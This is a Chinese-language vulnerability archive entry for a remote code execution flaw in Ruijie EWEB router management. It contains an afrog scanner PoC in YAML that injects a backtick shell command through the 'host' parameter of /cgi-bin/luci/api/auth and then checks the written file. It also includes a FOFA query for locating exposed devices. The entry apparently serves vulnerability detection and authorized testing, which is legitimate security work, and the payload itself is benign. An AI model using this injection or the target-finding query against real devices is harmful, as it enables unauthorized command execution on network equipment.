---
title: 'ruijie-eweb-route-auth-rce: 锐捷 EWEB auth 远程代码执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijie eweb
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-eweb-route-auth-rce.yaml
biupoc_url: https://poc.biu.life/ti/xBw7C0sVHFyby-7HV_tx19_VeUBrGLqzqiqqA09gMvYebZood5IQOK98nHtW7buhuRpNTGCKJ7MdFDN3yHYhIlu0ztC5wMNxv3GBZ2Wk5N95J6PVPbPgiFAmIMxVxQ
references:
- https://cloud.tencent.com/developer/article/2395090
- https://blog.csdn.net/weixin_42277564/article/details/131091907
- https://github.com/H4K6/Goby-POC/blob/main/%E9%94%90%E6%8D%B7NBR%E8%B7%AF%E7%94%B1%E5%99%A8%20EWEB%E7%BD%91%E7%AE%A1%E7%B3%BB%E7%BB%9F%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.json
- https://bbs.kanxue.com/thread-277386-1.htm
- https://github.com/dontian122/POC2/blob/main/wpoc/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3auth%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2612049.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-43163
- https://www.exploit-db.com/exploits/50930
- https://github.com/advisories/GHSA-5mc6-349v-53r3
---

# ruijie-eweb-route-auth-rce: 锐捷 EWEB auth 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xBw7C0sVHFyby-7HV_tx19_VeUBrGLqzqiqqA09gMvYebZood5IQOK98nHtW7buhuRpNTGCKJ7MdFDN3yHYhIlu0ztC5wMNxv3GBZ2Wk5N95J6PVPbPgiFAmIMxVxQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijie eweb
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷 EWEB 系列设备存在远程代码执行漏洞，攻击者可通过该漏洞在目标服务器上执行任意命令。fofa: body="cgi-bin/luci" && body="#f47f3e"

## PoC

```yaml
id: ruijie-eweb-route-auth-rce

info:
  name: 锐捷 EWEB auth 远程代码执行漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    锐捷 EWEB 系列设备存在远程代码执行漏洞，攻击者可通过该漏洞在目标服务器上执行任意命令。
    fofa: body="cgi-bin/luci" && body="#f47f3e"
  tags: ruijie,rce
  created: 2025/02/14

set:
  content: randomLowercase(10)
  filename: randomLowercase(10)
  md5content: md5(content)
rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/luci/api/auth
      headers:
        Content-Type: application/json
      body: |
        {"method":"checkNet","params":{"host":"`echo {{md5content}}>{{filename}}.txt`"}}
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /cgi-bin/{{filename}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(md5content))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ruijie-eweb-route-auth-rce-锐捷-eweb-auth-远程代码执行漏洞.yaml`](../../pocs/2025/2025_ruijie-eweb-route-auth-rce-锐捷-eweb-auth-远程代码执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-eweb-route-auth-rce.yaml
- https://cloud.tencent.com/developer/article/2395090
- https://blog.csdn.net/weixin_42277564/article/details/131091907
- https://github.com/H4K6/Goby-POC/blob/main/%E9%94%90%E6%8D%B7NBR%E8%B7%AF%E7%94%B1%E5%99%A8%20EWEB%E7%BD%91%E7%AE%A1%E7%B3%BB%E7%BB%9F%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.json
- https://bbs.kanxue.com/thread-277386-1.htm
- https://github.com/dontian122/POC2/blob/main/wpoc/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3auth%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2612049.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-43163
- https://www.exploit-db.com/exploits/50930
- https://github.com/advisories/GHSA-5mc6-349v-53r3
